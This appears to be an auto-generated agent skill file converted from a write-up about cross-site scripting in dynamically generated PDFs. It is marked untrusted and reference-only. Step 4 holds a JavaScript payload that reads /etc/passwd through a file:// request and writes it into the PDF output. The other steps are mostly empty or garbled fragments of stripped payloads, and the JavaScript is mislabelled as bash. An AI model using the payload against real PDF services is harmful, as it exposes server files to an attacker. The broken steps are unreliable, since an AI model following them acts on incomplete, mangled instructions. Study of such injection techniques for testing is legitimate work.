---
id: challenge-xss-with-dynamic-pdf-93f185
name: xss with dynamic pdf
description: If the website uses “wkhtmltopdf”, please also refer to this page.
category: pwn
triggers: [xss with dynamic pdf, general, unknown, xss, dynamic, pdf]
tools: [file]
artifacts: []
requires: [attachment]
auto: false
trusted: false
priority: 30
network: false
validation: imported
source_playbook: jesusgavancho-exploit-notes-f4e0e2b81032
source_type: challenge
version: 1.0.0
level: technique
depends_on: [pwn-category-overview]
references: [skill:pwn-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# xss with dynamic pdf

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `jesusgavancho-exploit-notes-f4e0e2b81032.json` (`TECH-2F09156B6BECB401`)
**Source validation:** `imported`

## When to use

- xss with dynamic pdf
- general
- Unknown

## Steps

### 1. Documented command 1

Run the documented command 1 and inspect its output.

**Expected:** document.write('test') ">XSS

### 2. Documented command 2

Run the documented command 2 and inspect its output.

**Expected:** document.write('')

### 3. Documented command 3

Run the documented command 3 and inspect its output.

**Expected:** ')">

### 4. Documented command 4

Run the documented command 4 and inspect its output.

```bash
x = new XMLHttpRequest();
	x.onload = function() {
		document.write(this.responseText)
	};
	x.open("GET", "file:///etc/passwd");
	x.send();
```

### 5. Documented command 5

Run the documented command 5 and inspect its output.

### 6. Documented command 6

Run the documented command 6 and inspect its output.

**Expected:** ')" />

## Placeholders to review

`GET`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
